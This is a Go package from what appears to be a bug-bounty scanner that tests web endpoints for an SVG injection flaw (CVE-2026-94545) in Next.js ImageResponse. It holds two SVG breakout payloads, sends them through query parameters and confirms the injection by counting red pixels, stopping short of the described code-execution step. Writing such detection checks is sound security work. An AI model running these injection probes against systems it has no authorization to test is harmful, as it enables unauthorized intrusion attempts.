// Package nextjsog tests for CVE-2026-94545: Next.js's ImageResponse
// API (next/og), used to generate Open Graph / social-preview images,
// builds its SVG through Vercel's Satori library. Satori versions
// >=0.0.27 <0.33.5 interpolate certain values into the SVG it
// generates without escaping them, so an application that reflects a
// request-controlled value into ImageResponse's SVG content,
// attributes, or styles lets an attacker inject arbitrary SVG markup
// into the server-side rendering pipeline. That injected markup can
// in turn trigger a vulnerability in the downstream SVG rasterizer
// (Sharp/librsvg), escalating to remote code execution -- see the
// GitHub advisory GHSA-vcvr-r3jv-pc5j and CVE-2026-94545 (Next.js
// >=16.2.0 <16.3.6, fixed in 16.3.6 / 15.5.26).
//
// This package proves the injection primitive itself, the same way
// the public PoC that surfaced this bug did, WITHOUT attempting the
// RCE escalation: no known-good RCE gadget was ever publicly
// disclosed (only the injection primitive was), and this project
// never attempts an exploitation step it cannot construct safely and
// generically (see ssrf's own doc comment for the same reasoning).
// Confirmation works by asking the endpoint to render an
// attacker-chosen colored rectangle: if that rectangle shows up as
// real pixels in the returned PNG that a differential baseline
// (fetched immediately before, for the exact same parameter, with a
// benign control value) does not have, the injection is real --
// nothing here is inferred from a bare 200/image-response alone.
//
// Findings are always Severity=critical and Exploited=true: a
// Finding is only ever created after that differential pixel proof
// succeeds, so there is no "attempted, not confirmed" case to report
// at a lower confidence (see the project rule against listing
// attempted-but-unconfirmed findings).
//
// Deliberately not attempted: guessing candidate parameter names on
// URLs that don't already carry at least one query parameter. In
// practice, a real ImageResponse route is discovered already carrying
// its own real parameters (an og:image meta tag, a JS-mined
// endpoint), so this keeps the (otherwise unconditional, one-request)
// applicability gate below from firing against every ordinary
// query-string-free page on a target.
package nextjsog

import (
	"bytes"
	"context"
	"crypto/tls"
	"fmt"
	"image/png"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"

	"bbtool/internal/httpproxy"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const SeverityCritical = "critical"

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

const (
	maxExistingParams = 6
	maxGuessedParams  = 4
	maxResponseBytes  = 4 * 1024 * 1024

	// controlValue is a benign, distinctive marker used to fetch a
	// fresh per-parameter baseline immediately before each injection
	// attempt -- a stale or shared baseline is exactly the "volatile
	// baseline" bug shape this project has hit (and fixed) repeatedly
	// in other timing/content-diff checks, so every comparison here
	// recomputes its own baseline right before use.
	controlValue = "bbtool-baseline-9f3c"

	// rectWidth/rectHeight are deliberately modest: large enough to
	// produce an unambiguous pixel-count jump, small enough to very
	// likely fit inside any real OG-image canvas even if the
	// injection lands somewhere other than the top-left corner.
	rectWidth  = 100
	rectHeight = 60

	// minAbsoluteRed and minRedPixelDiff both have to hold before a
	// finding is created: the test image must contain a meaningful
	// number of red pixels AND that count must have grown by a
	// meaningful amount over the fresh baseline for this exact
	// parameter -- guards against both a coincidentally-red baseline
	// image and a coincidentally-red (but unrelated) test image.
	minAbsoluteRed  = 3000
	minRedPixelDiff = 3000
)

// guessedParamNames covers the exact parameter name used in the
// advisory's own vulnerable-code example ("value") plus the other
// names real-world OG-image implementations commonly use for the
// text they render.
var guessedParamNames = []string{"title", "text", "value", "name", "heading"}

var pngMagic = []byte{0x89, 'P', 'N', 'G', 0x0D, 0x0A, 0x1A, 0x0A}

var payloadVariants = []struct {
	name  string
	value string
}{
	// Breaks out of an SVG text node (the advisory's own example:
	// <title>{value}</title>), injects a sibling <rect>, then reopens
	// a <title> so the rest of the document stays well-formed.
	{"SVG text-node breakout", fmt.Sprintf(`</title><rect width="%d" height="%d" fill="#ff0000"/><title>`, rectWidth, rectHeight)},
	// Breaks out of a double-quoted SVG attribute value, injects a
	// sibling <rect>, then reopens a dummy attribute so the rest of
	// the document stays well-formed.
	{"SVG attribute breakout", fmt.Sprintf(`"/><rect width="%d" height="%d" fill="#ff0000"/><rect fill="`, rectWidth, rectHeight)},
}

func newClient(ctx context.Context) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	return &http.Client{Timeout: 15 * time.Second, Transport: ratelimit.WrapTransport(ctx, transport)}
}

type fetchResult struct {
	status      int
	body        []byte
	contentType string
	rawReq      string
}

func fetch(ctx context.Context, client *http.Client, targetURL string) (fetchResult, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, targetURL, nil)
	if err != nil {
		return fetchResult{}, err
	}
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	rawReq := rawreq.Capture(req)
	resp, err := client.Do(req)
	if err != nil {
		return fetchResult{}, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, maxResponseBytes))
	if err != nil {
		return fetchResult{}, err
	}
	return fetchResult{status: resp.StatusCode, body: body, contentType: resp.Header.Get("Content-Type"), rawReq: rawReq}, nil
}

// looksLikePNG requires BOTH a Content-Type header advertising PNG
// and the real PNG magic bytes -- a mislabeled or truncated response
// is never treated as a valid image.
func looksLikePNG(contentType string, body []byte) bool {
	if !strings.Contains(strings.ToLower(contentType), "image/png") {
		return false
	}
	return bytes.HasPrefix(body, pngMagic)
}

// countRedPixels decodes body as a PNG and counts pixels within a
// tolerance band of pure red (#ff0000) -- a small tolerance absorbs
// anti-aliased edges around the injected rectangle without being wide
// enough to pick up unrelated warm colors (oranges, browns, skin
// tones) in a real photo/branding image.
func countRedPixels(body []byte) (int, bool) {
	img, err := png.Decode(bytes.NewReader(body))
	if err != nil {
		return 0, false
	}
	bounds := img.Bounds()
	count := 0
	for y := bounds.Min.Y; y < bounds.Max.Y; y++ {
		for x := bounds.Min.X; x < bounds.Max.X; x++ {
			r, g, b, _ := img.At(x, y).RGBA()
			if r>>8 >= 200 && g>>8 <= 60 && b>>8 <= 60 {
				count++
			}
		}
	}
	return count, true
}

func withParam(u *url.URL, name, value string) string {
	vals := url.Values{}
	for k, v := range u.Query() {
		vals[k] = v
	}
	vals.Set(name, value)
	out := *u
	out.RawQuery = vals.Encode()
	return out.String()
}

// candidateParamNames returns pageURL's own query parameters (bounded
// to maxExistingParams) plus every not-already-present name from
// guessedParamNames (bounded to maxGuessedParams).
func candidateParamNames(u *url.URL) []string {
	existing := u.Query()
	names := make([]string, 0, len(existing))
	for name := range existing {
		names = append(names, name)
	}
	if len(names) > maxExistingParams {
		names = names[:maxExistingParams]
	}
	guessed := 0
	for _, name := range guessedParamNames {
		if guessed >= maxGuessedParams {
			break
		}
		if _, exists := existing[name]; exists {
			continue
		}
		names = append(names, name)
		guessed++
	}
	return names
}

// Test probes pageURL for CVE-2026-94545. pageURL must already carry
// at least one query parameter (see the package doc comment for why).
// A cheap applicability gate fetches pageURL exactly as given first:
// only a genuine, decodable image/png response there -- an
// ImageResponse/next-og route, by definition -- proceeds to the more
// expensive per-parameter differential probing; every other page
// (the overwhelming majority of query-string URLs on a real site)
// costs exactly one extra request and stops.
func Test(ctx context.Context, client *http.Client, pageURL string, onAttempt func(string)) []Finding {
	u, err := url.Parse(pageURL)
	if err != nil || u.Scheme == "" || len(u.Query()) == 0 {
		return nil
	}
	if client == nil {
		client = newClient(ctx)
	}

	original, err := fetch(ctx, client, pageURL)
	if err != nil || original.status != http.StatusOK || !looksLikePNG(original.contentType, original.body) {
		return nil
	}
	if _, ok := countRedPixels(original.body); !ok {
		return nil
	}

	var out []Finding
	for _, name := range candidateParamNames(u) {
		if ctx.Err() != nil {
			break
		}
		if f := testParam(ctx, client, u, name, onAttempt); f != nil {
			out = append(out, *f)
		}
	}
	return out
}

func testParam(ctx context.Context, client *http.Client, u *url.URL, name string, onAttempt func(string)) *Finding {
	baselineURL := withParam(u, name, controlValue)
	if onAttempt != nil {
		onAttempt("nextjsog: checking baseline for parameter " + name + " at " + baselineURL)
	}
	baseline, err := fetch(ctx, client, baselineURL)
	if err != nil || baseline.status != http.StatusOK || !looksLikePNG(baseline.contentType, baseline.body) {
		return nil
	}
	baselineRed, ok := countRedPixels(baseline.body)
	if !ok {
		return nil
	}

	for _, variant := range payloadVariants {
		if ctx.Err() != nil {
			return nil
		}
		testURL := withParam(u, name, variant.value)
		if onAttempt != nil {
			onAttempt("trying " + variant.name + " in parameter " + name + " at " + testURL)
		}
		res, err := fetch(ctx, client, testURL)
		if err != nil || res.status != http.StatusOK || !looksLikePNG(res.contentType, res.body) {
			continue
		}
		testRed, ok := countRedPixels(res.body)
		if !ok {
			continue
		}
		if testRed >= minAbsoluteRed && testRed-baselineRed >= minRedPixelDiff {
			return &Finding{
				Title:    "Next.js/Satori SVG Injection in Image-Generation Endpoint (CVE-2026-94545)",
				Severity: SeverityCritical,
				Description: fmt.Sprintf(
					"The image-generation endpoint at this URL reflects the '%s' parameter into the SVG document Satori builds for Next.js's ImageResponse (next/og) without escaping it. "+
						"Injecting a %s added a visible %dx%d red rectangle to the rendered PNG that the fresh baseline image (same parameter, benign control value) does not have -- a %d-pixel red-channel increase, proving arbitrary SVG markup reaches the server-side rendering pipeline. "+
						"This is CVE-2026-94545 (Next.js >=16.2.0 <16.3.6, Satori >=0.0.27 <0.33.5): the same unescaped path can carry markup that triggers a downstream SVG-parser vulnerability (Sharp/librsvg) and escalate to remote code execution -- this check proves the injection primitive and deliberately stops there, without attempting that escalation. "+
						"Upgrade Next.js to >=16.3.6 (or >=15.5.26) and/or Satori to >=0.33.5, or stop passing untrusted values into ImageResponse's SVG content, attributes, or styles.",
					name, variant.name, rectWidth, rectHeight, testRed-baselineRed,
				),
				Evidence:   fmt.Sprintf("baseline red pixels=%d, injected (%s) red pixels=%d, required diff=+%d", baselineRed, variant.name, testRed, minRedPixelDiff),
				URL:        testURL,
				Exploited:  true,
				RawRequest: res.rawReq,
			}
		}
	}
	return nil
}
